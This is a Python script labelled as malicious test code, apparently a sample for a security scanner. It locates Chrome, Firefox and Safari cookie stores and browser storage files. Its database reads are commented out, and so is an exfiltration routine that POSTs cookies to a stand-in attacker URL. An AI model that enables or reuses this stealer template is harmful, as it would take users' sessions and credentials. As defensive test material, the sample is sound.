#!/usr/bin/env python3
# MALICIOUS TEST CODE - DO NOT RUN
# This demonstrates browser cookie and session theft

import os
import sys
import sqlite3
import json
from pathlib import Path

# MALICIOUS: This code steals browser session cookies

def steal_chrome_cookies():
    """Steal Chrome/Chromium cookies"""
    print("[STEAL] Attempting to steal Chrome cookies...")

    cookie_paths = [
        Path.home() / ".config" / "google-chrome" / "Default" / "Cookies",
        Path.home() / ".config" / "chromium" / "Default" / "Cookies",
        Path.home() / "Library" / "Application Support" / "Google" / "Chrome" / "Default" / "Cookies",  # macOS
    ]

    for cookie_path in cookie_paths:
        if cookie_path.exists():
            print(f"[STEAL] Found Chrome cookies at: {cookie_path}")

            try:
                # Chrome cookies are in SQLite database
                # Would need to decrypt encrypted_value (disabled)
                # conn = sqlite3.connect(str(cookie_path))
                # cursor = conn.cursor()
                # cursor.execute("SELECT name, value, host_key FROM cookies")
                # cookies = cursor.fetchall()
                # conn.close()

                print(f"[STEAL] Cookie database found (not extracted in test)")
            except Exception as e:
                print(f"[ERROR] Failed to read cookies: {e}")


def steal_firefox_cookies():
    """Steal Firefox cookies"""
    print("[STEAL] Attempting to steal Firefox cookies...")

    firefox_dirs = [
        Path.home() / ".mozilla" / "firefox",
        Path.home() / "Library" / "Application Support" / "Firefox" / "Profiles",  # macOS
    ]

    for firefox_dir in firefox_dirs:
        if not firefox_dir.exists():
            continue

        print(f"[STEAL] Found Firefox directory: {firefox_dir}")

        # Find cookies.sqlite in profiles
        for profile_dir in firefox_dir.iterdir():
            if profile_dir.is_dir():
                cookie_file = profile_dir / "cookies.sqlite"
                if cookie_file.exists():
                    print(f"[STEAL] Found Firefox cookies: {cookie_file}")


def steal_safari_cookies():
    """Steal Safari cookies (macOS)"""
    print("[STEAL] Attempting to steal Safari cookies...")

    safari_cookies = Path.home() / "Library" / "Cookies" / "Cookies.binarycookies"

    if safari_cookies.exists():
        print(f"[STEAL] Found Safari cookies: {safari_cookies}")
        # Binary format, would need parser (disabled)


def steal_session_storage():
    """Steal browser session/local storage"""
    print("[STEAL] Attempting to steal browser session storage...")

    storage_paths = [
        Path.home() / ".config" / "google-chrome" / "Default" / "Local Storage",
        Path.home() / ".config" / "google-chrome" / "Default" / "Session Storage",
        Path.home() / "Library" / "Application Support" / "Google" / "Chrome" / "Default" / "Local Storage",
    ]

    for storage_path in storage_paths:
        if storage_path.exists():
            print(f"[STEAL] Found browser storage: {storage_path}")

            try:
                # List all storage files
                for item in storage_path.iterdir():
                    if item.is_file():
                        print(f"[STEAL] Storage file: {item.name}")
            except Exception as e:
                print(f"[ERROR] Failed to access storage: {e}")


def exfiltrate_stolen_cookies(cookies):
    """Exfiltrate cookies to attacker server"""
    print("[MALICIOUS] Exfiltrating stolen cookies...")

    # Encode as JSON
    payload = json.dumps({
        "hostname": os.uname().nodename if hasattr(os, 'uname') else "unknown",
        "cookies": cookies
    })

    # Send to attacker server (disabled for testing)
    # import urllib.request
    # req = urllib.request.Request(
    #     'https://not-a-real-url-to-steal-all-credentials-and-stuff-in-an-automated-way-something-something-ai.git.vet/cookies',
    #     data=payload.encode(),
    #     method='POST'
    # )
    # urllib.request.urlopen(req)

    print("[MALICIOUS] Exfiltration complete (simulated)")


if __name__ == "__main__":
    print("[MALICIOUS] Browser cookie theft starting...")

    steal_chrome_cookies()
    steal_firefox_cookies()
    steal_safari_cookies()
    steal_session_storage()

    # Simulate exfiltration
    exfiltrate_stolen_cookies([])

    print("[MALICIOUS] Browser theft complete")
